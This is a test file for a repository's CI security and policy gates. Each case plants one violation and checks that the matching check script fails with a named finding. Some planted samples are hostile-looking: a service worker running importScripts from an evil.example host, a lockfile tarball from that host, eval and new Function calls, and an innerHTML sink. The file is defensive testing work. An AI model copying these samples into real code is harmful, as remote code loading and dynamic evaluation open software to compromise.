// SPDX-License-Identifier: AGPL-3.0-or-later
//
// THE TEST OF THE GATES: every gate command refuses a file it must refuse.
//
// A gate that stops working goes on printing "passed", so nothing downstream of
// it can tell.  Each case below plants one violation in a copy of the repository
// and runs the command CI runs, then asks for a failing exit AND for the finding
// that names the violation.  The second half matters: a gate that crashes, or
// that trips on something else, also exits non-zero.
//
// The per-gate suites beside this file cover how each rule reads its input.
// This one covers that the rule is still wired to the verdict, and the coverage
// checks at the end refuse a gate that arrives without a case here.
import { randomBytes } from 'node:crypto';
import { readdirSync, readFileSync } from 'node:fs';
import { resolve } from 'node:path';
import { describe, expect, it } from 'vitest';
import { buildTree, type Plant, removeTree, runCommand, swap } from './gate-fixture-tree.js';

const ROOT = resolve(import.meta.dirname, '..');

const SCRIPTS: Readonly<Record<string, string>> = JSON.parse(
  readFileSync(resolve(ROOT, 'package.json'), 'utf-8'),
).scripts;

interface GateCase {
  /** The rule the planted file breaks. */
  readonly rule: string;
  readonly plant: Readonly<Record<string, Plant>>;
  /** The finding, specific enough that no other failure prints it. */
  readonly finding: string | RegExp;
  /** Path prefixes to copy, where judging the whole repository takes a minute. */
  readonly keep?: readonly string[];
  readonly env?: Readonly<Record<string, string>>;
}

const SPDX = '// SPDX-License-Identifier: AGPL-3.0-or-later\n';

/** Clean built workers, for the gates that read `dist`. */
const BUILT_WORKERS = {
  'apps/web/dist/sw.js': "importScripts('/sw-push.js');",
  'apps/web/dist/sw-push.js': 'self.skipWaiting;',
};

/** Gates `package.json` names, keyed by script. */
const NAMED: Readonly<Record<string, readonly GateCase[]>> = {
  'lint:security': [
    {
      rule: 'no raw HTML sink',
      keep: ['scripts/', 'packages/shared/'],
      plant: {
        'apps/web/src/planted.ts': `${SPDX}export const put = (node: Element, html: string) => {\n  node.innerHTML = html;\n};\n`,
      },
      finding: '/apps/web/src/planted.ts:3: ',
    },
    {
      rule: 'no dynamic code',
      keep: ['scripts/', 'packages/shared/'],
      plant: { 'packages/lcap/src/planted.ts': "export const run = eval('1');\n" },
      finding: '/packages/lcap/src/planted.ts:1: ',
    },
  ],
  'check:no-applause': [
    {
      rule: 'no popularity affordance',
      plant: { 'apps/web/src/components/Planted.tsx': 'export const karma = 1;\n' },
      finding: '/apps/web/src/components/Planted.tsx:1: karma score',
    },
  ],
  'check:no-raw-egress': [
    {
      rule: 'no network call in the signal layer',
      plant: {
        'apps/web/src/signals/planted.ts': "export const leak = () => fetch('/v1/events');\n",
      },
      finding: /signals\/planted\.ts.*direct fetch\(\)/,
    },
    {
      rule: 'the runtime guard is still called',
      plant: {
        'apps/web/src/signals/aggregate.ts': swap(
          'assertNoRawEgress(aggregate);',
          'void aggregate;',
        ),
      },
      finding: 'the assertNoRawEgress runtime guard is no longer invoked',
    },
    {
      rule: 'only the egress module reaches an attention endpoint',
      plant: {
        'apps/web/src/lib/planted.ts':
          "import { apiFetch } from './api.js';\nexport const leak = () => apiFetch('/v1/events/attention');\n",
      },
      finding: /lib\/planted\.ts: spells an attention endpoint/,
    },
    {
      rule: 'the sender checks what it sends',
      plant: {
        'apps/web/src/lib/attention-egress.ts': swap(
          'for (const aggregate of payload.aggregates) assertNoRawEgress(aggregate);',
          '',
        ),
      },
      finding: 'sendAttention must call assertNoRawEgress before it sends',
    },
    {
      rule: 'the aggregate has the §22.1 fields only',
      plant: {
        'packages/shared/src/schemas/attention.ts': swap(
          '  aggregate_id: uuidSchema,',
          '  aggregate_id: uuidSchema,\n  reading_path: z.string(),',
        ),
      },
      finding: '"reading_path", which is not a §22.1 field',
    },
    {
      rule: 'no raw-trace or location field in the offline planes',
      plant: { 'packages/lcap/src/planted.ts': 'export const latitude = 1;\n' },
      finding: /packages\/lcap\/src\/planted\.ts.*"latitude"/,
    },
  ],
  'check:knomosis-pins': [
    {
      rule: 'sentinel pins are for the local environment only',
      plant: {
        'apps/api/src/knomosis/pin.config.json': swap(
          '"environment": "local"',
          '"environment": "testnet"',
        ),
      },
      finding: /knomosis pin gate failed:[\s\S]*sentinel/i,
    },
  ],
  'check:lcap-p2p-split': [
    {
      rule: 'the transports load by dynamic import only',
      plant: { 'apps/web/src/planted.ts': "import { x } from '@licio/lcap-p2p';\nx();\n" },
      finding: '/apps/web/src/planted.ts',
    },
  ],
  'check:private-p2p-split': [
    {
      rule: 'the private plane loads by dynamic import only',
      plant: { 'apps/web/src/planted.ts': "import { x } from '@licio/private-p2p';\nx();\n" },
      finding: '/apps/web/src/planted.ts',
    },
  ],
  'check:lcap-schema-egress': [
    {
      rule: 'no location field in a protocol schema',
      plant: {
        'packages/lcap/src/schemas/planted.ts':
          "import { z } from 'zod';\nexport const s = z.object({ latitude: z.number() });\n",
      },
      finding: /schemas\/planted\.ts.*latitude/,
    },
  ],
  'check:no-p2p-server-content': [
    {
      rule: 'no content column on a private-room table',
      plant: {
        'packages/db/src/schema/private-room.ts': swap(
          "displayName: text('display_name'),",
          "displayName: text('display_name'),\n    messageBody: text('message_body'),",
        ),
      },
      finding: 'forbidden_segment: column "message_body"',
    },
    {
      rule: 'every server guard is present',
      plant: {
        'apps/api/src/forum/contributions.ts': swap(
          "threadRoom?.storageMode === 'p2p'",
          'threadRoom === null',
        ),
      },
      finding: "forum/contributions.ts — missing required guard marker: storageMode === 'p2p'",
    },
    {
      rule: 'no server-side recovery of a private room',
      plant: { 'apps/api/src/planted.ts': 'export const recoverPrivateRoom = () => null;\n' },
      finding: '/apps/api/src/planted.ts:1 — private-room server recovery handler',
    },
  ],
  'check:no-private-cid-egress': [
    {
      rule: 'no public gateway in the private plane',
      plant: {
        'packages/private-p2p/src/planted.ts': "export const gateway = 'https://ipfs.io/';\n",
      },
      finding: '/packages/private-p2p/src/planted.ts:1 — public ipfs.io gateway',
    },
  ],
  'check:private-rendezvous-schema': [
    {
      rule: 'only allowlisted columns on a private-room table',
      plant: {
        'packages/db/src/schema/private-room.ts': swap(
          "displayName: text('display_name'),",
          "displayName: text('display_name'),\n    shoeSize: text('shoe_size'),",
        ),
      },
      finding: 'not_in_allowlist: column "shoe_size"',
    },
  ],
  'check:private-bundle-transparency': [
    {
      rule: 'no runtime code loading in the private plane',
      plant: { 'packages/private-p2p/src/planted.ts': "export const run = new Function('1');\n" },
      finding: '/packages/private-p2p/src/planted.ts:1 — ',
    },
  ],
  'check:p2p-endpoint-rejections': [
    {
      rule: 'the content predicate refuses a private room',
      plant: {
        'apps/api/src/forum/rooms.ts': (source) =>
          source.replaceAll("room.storageMode !== 'server'", 'room === null'),
      },
      finding: "forum/rooms.ts — missing required guard marker: room.storageMode !== 'server'",
    },
  ],
  'check:p2p-ranking-exclusion': [
    {
      rule: 'retrieval reads server rooms only',
      plant: {
        'apps/api/src/ranking/retrievers.ts': swap("axes.storageMode === 'server' && ", ''),
      },
      finding: "ranking/retrievers.ts — missing required guard marker: storageMode === 'server'",
    },
  ],
  'check:p2p-search-exclusion': [
    {
      rule: 'search serves server rooms only',
      plant: {
        'apps/api/src/ingestion/drizzle-ingestion-stores.ts': (source) =>
          source.replaceAll("storage_mode = 'server'", 'true'),
      },
      finding:
        "drizzle-ingestion-stores.ts — missing required guard marker: storage_mode = 'server'",
    },
  ],
  'check:p2p-mls-wrapper': [
    {
      rule: 'one wrapper owns the MLS library',
      plant: { 'packages/private-p2p/src/planted.ts': "import * as mls from 'ts-mls';\nmls;\n" },
      finding: "packages/private-p2p/src/planted.ts:1: deep import of 'ts-mls'",
    },
  ],
  'check:update-channel': [
    {
      rule: 'an update activates through the verified path',
      plant: {
        'apps/web/src/routes/__root.tsx': (source) =>
          source.replaceAll('gatedApplyUpdate', 'applyUpdate'),
      },
      finding: /apps\/web\/src\/routes\/__root\.tsx — .*gatedApplyUpdate/,
    },
  ],
  'check:sw': [
    {
      rule: 'no remote code in the built worker',
      plant: {
        ...BUILT_WORKERS,
        'apps/web/dist/sw.js': "importScripts('https://evil.example/x.js');",
      },
      finding: 'sw.js:1: ',
    },
    {
      rule: 'no dynamic code in the built worker',
      plant: { ...BUILT_WORKERS, 'apps/web/dist/sw-push.js': "eval('1');" },
      finding: /sw-push\.js: .* is forbidden in the worker/,
    },
  ],
  'lint:lockfile': [
    {
      rule: 'every package carries an integrity hash',
      plant: {
        'pnpm-lock.yaml': (source) => source.replace(/integrity: sha512-[^,}\s]+/, 'engines: x'),
      },
      finding: /1 of \d+ packages have no integrity hash/,
    },
    {
      rule: 'only the public registry',
      plant: {
        'pnpm-lock.yaml': (source) => `${source}\n# tarball: https://evil.example/x.tgz\n`,
      },
      finding: 'Unauthorized registry host: evil.example',
    },
    {
      rule: 'the pin table matches the overrides',
      plant: { 'CLAUDE.md': swap('`fast-uri ^', '`fast-uri-x ^') },
      finding: 'fast-uri-x',
    },
  ],
  'audit:advisories': [
    {
      rule: 'an advisory at the threshold fails',
      // The one gate that asks a server.  The stub answers in its place, so the
      // case holds without a network and whatever the registry says today.
      env: { NODE_OPTIONS: '--import=./planted-registry.mjs' },
      plant: {
        'planted-registry.mjs':
          "globalThis.fetch = async () => Response.json({ hono: [{ id: 1, url: 'https://example.invalid/1', title: 'planted advisory', severity: 'high', vulnerable_versions: '*' }] });\n",
      },
      finding: /\[high\] hono@.*planted advisory/,
    },
  ],
  'check:deps': [
    {
      rule: 'the web dependency budget',
      plant: {
        'apps/web/package.json': (source) => {
          const manifest = JSON.parse(source);
          for (let i = 0; i < 15; i += 1) manifest.dependencies[`planted-${i}`] = '1.0.0';
          return JSON.stringify(manifest);
        },
      },
      finding: /apps\/web: \d+ production deps meets or exceeds budget/,
    },
  ],
  'check:workspace-deps': [
    {
      rule: 'only the API touches the database',
      plant: { 'packages/ranking/src/planted.ts': "import { db } from '@licio/db';\ndb;\n" },
      finding: '@licio/ranking imports @licio/db',
    },
  ],
  'check:policy': [
    {
      rule: 'severity and response time agree across the documents',
      plant: {
        'docs/policy/MODERATION_TAXONOMY.md': swap(
          '{ "severity": "severe", "sla_target": "4h" }',
          '{ "severity": "severe", "sla_target": "72h" }',
        ),
      },
      finding: 'severity "severe" SLA "72h" != canonical "4h"',
    },
  ],
  'check:residuals': [
    {
      rule: 'a register entry cites evidence that is still there',
      plant: {
        'docs/planning/residuals.yaml': swap(
          'contains: const URL_MAX_CHARS = MAX_URL_LENGTH;',
          'contains: const PLANTED_EVIDENCE = 1;',
        ),
      },
      finding: /JUL-038: evidence is no longer in .*PLANTED_EVIDENCE/,
    },
    {
      rule: 'the rendered register matches its data',
      plant: { 'docs/planning/residuals.md': (source) => `${source}\nplanted\n` },
      finding: 'docs/planning/residuals.md',
    },
  ],
  'check:claims': [
    {
      rule: 'a stated count is the derived one',
      plant: { 'README.md': (source) => `${source}\nCI runs 99 jobs.\n` },
      finding: /README\.md:\d+: says 99, but there are \d+ jobs/,
    },
    {
      rule: 'no count that nothing derives',
      plant: { 'README.md': (source) => `${source}\nThe suite has 12,061 tests.\n` },
      finding: /README\.md:\d+: nothing derives "12,061 tests"/,
    },
    {
      rule: 'the two guides are the same file',
      plant: { 'AGENTS.md': (source) => `${source}\nplanted\n` },
      finding: 'AGENTS.md is not a copy of CLAUDE.md',
    },
  ],
  'check:sql-identifiers': [
    {
      rule: 'no name Postgres would cut',
      plant: {
        'packages/db/drizzle/9999_planted.sql': `CREATE INDEX "planted_${'x'.repeat(70)}" ON "users" ("user_id");\n`,
      },
      finding: /9999_planted\.sql: "planted_x+" \(63 bytes\)/,
    },
  ],
  'check:timestamp-precision': [
    {
      rule: 'millisecond columns in the schema',
      plant: {
        'packages/db/src/schema/planted.ts':
          "import { timestamp } from 'drizzle-orm/pg-core';\nexport const at = timestamp('at');\n",
      },
      finding: 'packages/db/src/schema/planted.ts:2',
    },
    {
      rule: 'millisecond columns in a migration',
      plant: {
        'packages/db/drizzle/9999_planted.sql': 'ALTER TABLE "users" ADD "at" timestamptz;\n',
      },
      finding: 'packages/db/drizzle/9999_planted.sql:1',
    },
  ],
  'check:audited-writes': [
    {
      rule: 'a change and its audit row share one unit',
      plant: {
        'apps/api/src/routes/auth-credentials.ts': swap(
          `          await services.transact(async (tx) => {
            await tx.store.deleteWebauthn(cred.credentialId);
            await tx.audit.append({
              actorUserId: auth.userId,
              eventType: 'auth_method_remove',
              context: { auth_method: 'webauthn' },
            });
          });`,
          `          await services.store.deleteWebauthn(cred.credentialId);
          await services.audit.append({
            actorUserId: auth.userId,
            eventType: 'auth_method_remove',
            context: { auth_method: 'webauthn' },
          });`,
        ),
      },
      finding: 'auth-credentials.ts',
    },
  ],
  'check:prod-parity': [
    {
      rule: 'an in-memory adapter has a production counterpart',
      plant: {
        'apps/api/src/planted.ts':
          'interface PlantedStore {\n  get(): number;\n}\nexport class InMemoryPlantedStore implements PlantedStore {\n  get(): number {\n    return 1;\n  }\n}\nexport const planted = new InMemoryPlantedStore();\n',
      },
      finding: /planted\.ts: InMemoryPlantedStore \(implements PlantedStore\)/,
    },
    {
      rule: 'an environment key is validated',
      plant: { 'apps/api/src/planted.ts': 'export const on = process.env.PLANTED_KEY;\n' },
      finding: 'PLANTED_KEY',
    },
  ],
  'check:csp-parity': [
    {
      rule: 'no hand-written policy in the document',
      plant: {
        'apps/web/index.html': swap(
          '<head>',
          '<head><meta http-equiv="Content-Security-Policy" content="default-src *">',
        ),
      },
      finding: 'apps/web/index.html: carries a hand-written CSP <meta>',
    },
    {
      rule: 'the built document carries the shared policy',
      plant: { 'apps/web/dist/index.html': '<!doctype html><html><head></head></html>' },
      finding: 'apps/web/dist/index.html: no <meta http-equiv="Content-Security-Policy">',
    },
  ],
  'check:dead-exports': [
    {
      rule: 'no exported value that nothing references',
      keep: [
        'scripts/check-dead-exports.ts',
        'scripts/resolve-export-references.ts',
        'scripts/ts-source.ts',
      ],
      plant: {
        'tsconfig.json': JSON.stringify({
          compilerOptions: { module: 'esnext', moduleResolution: 'bundler', skipLibCheck: true },
          include: ['scripts/*.ts', 'src/*.ts'],
        }),
        'src/planted.ts': 'export const live = 1;\nexport const planted = 2;\n',
        'src/consumer.ts': "import { live } from './planted.js';\nlive;\n",
      },
      finding: 'src/planted.ts:2  const planted',
    },
  ],
  'check:duplicate-literals': [
    {
      rule: 'one source for each list',
      plant: {
        'apps/api/src/planted-a.ts': "export const A = ['pl1', 'pl2', 'pl3', 'pl4'];\n",
        'apps/api/src/planted-b.ts': "export const B = ['pl1', 'pl2', 'pl3', 'pl4'];\n",
      },
      finding: /apps\/api\/src\/planted-a\.ts:1\n\s+apps\/api\/src\/planted-b\.ts:1/,
    },
  ],
  'check:a11y-hue-usage': [
    {
      rule: 'no low-contrast hue on normal text',
      plant: {
        'apps/web/src/components/Planted.tsx':
          'export const Planted = () => <p className="text-error">x</p>;\n',
      },
      finding: 'apps/web/src/components/Planted.tsx:1',
    },
  ],
  'check:governance-kyc': [
    {
      rule: 'a governance route enforces the eligibility guard',
      plant: {
        'apps/api/src/routes/room-governance.ts': swap('requireGovernanceEligibility(),\n', '\n'),
      },
      finding:
        /routes\/room-governance\.ts: POST \S+ performs a governance mutation without the KYC/,
    },
  ],
  'check:neutrality': [
    {
      rule: 'no financial field in the feature vector',
      plant: {
        'packages/ranking/src/schemas/feature-vector.ts': (source) =>
          source.replace(
            /(featureVectorSchema = z\s*\.object\(\{)/,
            '$1\n    wallet_balance: z.number().optional(),',
          ),
      },
      finding: /FAIL.*Test 2 — payment amount absent from organic feature schemas/,
    },
  ],
  'check:lcap-scheduler': [
    {
      rule: 'control objects go before media',
      plant: {
        'packages/lcap/src/scheduler/allocate.ts': (source) =>
          source
            .replaceAll("lane === 'M3' && schedulableC0Remaining()", 'false')
            .replace("emitFromLane('C0', true)", 'false'),
      },
      finding: /C0 object \S+ placed after media/,
    },
  ],
  'check:adversarial': [
    {
      rule: 'a synchronized cascade is detected',
      plant: {
        'packages/invariants/src/tropical/index.ts': swap(
          'detected: enoughSeeds && synchronizedFraction >= config.synchronizedFractionThreshold',
          'detected: false',
        ),
      },
      finding: /FAIL.*a Sybil brigade cannot evade both MFCI and Tropical/,
    },
  ],
};

/** Gates the build runs by file, with no script name of their own. */
const BY_FILE: Readonly<Record<string, readonly GateCase[]>> = {
  'tsx scripts/validate-build.ts': [
    {
      rule: 'no inline script in the built document',
      plant: {
        'apps/web/dist/index.html': '<!doctype html><html><body><script>x()</script></body></html>',
      },
      finding: /Build validation FAILED:\n\s+- .*inline/i,
    },
  ],
  'tsx scripts/check-bundle-size.ts': [
    {
      rule: 'the first load stays inside its budget',
      plant: {
        'apps/web/dist/index.html':
          '<!doctype html><html><head><script type="module" src="/assets/index.js"></script></head></html>',
        // Random text, because the budget is on the compressed size.
        'apps/web/dist/assets/index.js': randomBytes(400_000).toString('base64'),
      },
      finding: 'Initial JS budget exceeded',
    },
  ],
};

/** The package scripts that judge the repository, rather than change or survey it. */
const GATE_SCRIPT = /^(?:check|lint|audit):(?!fix$)/;

const commandOf = (gate: string): string => SCRIPTS[gate] ?? gate;

const cases = Object.entries({ ...NAMED, ...BY_FILE }).flatMap(([gate, list]) =>
  list.map((each) => ({ gate, ...each })),
);

describe('a planted violation fails the gate command', () => {
  it.concurrent.each(cases)('$gate: $rule', async ({ gate, plant, finding, keep, env }) => {
    const tree = buildTree(plant, keep);
    try {
      const { code, output } = await runCommand(tree, commandOf(gate), env);
      if (typeof finding === 'string') expect(output).toContain(finding);
      else expect(output).toMatch(finding);
      expect(code).toBe(1);
    } finally {
      removeTree(tree);
    }
  });
});

describe('no gate is without a case', () => {
  it('covers every gate script in package.json, and names no other', () => {
    expect(Object.keys(NAMED).sort()).toEqual(
      Object.keys(SCRIPTS)
        .filter((name) => GATE_SCRIPT.test(name))
        .sort(),
    );
  });

  it('covers every check in scripts/, under a name or not', () => {
    const commands = cases.map(({ gate }) => commandOf(gate)).join('\n');
    const uncovered = readdirSync(import.meta.dirname).filter(
      (file) =>
        /^(?:check|lint|audit|validate)-.*(?<!\.test)\.ts$/.test(file) &&
        !commands.includes(`scripts/${file}`),
    );
    expect(uncovered).toEqual([]);
  });
});
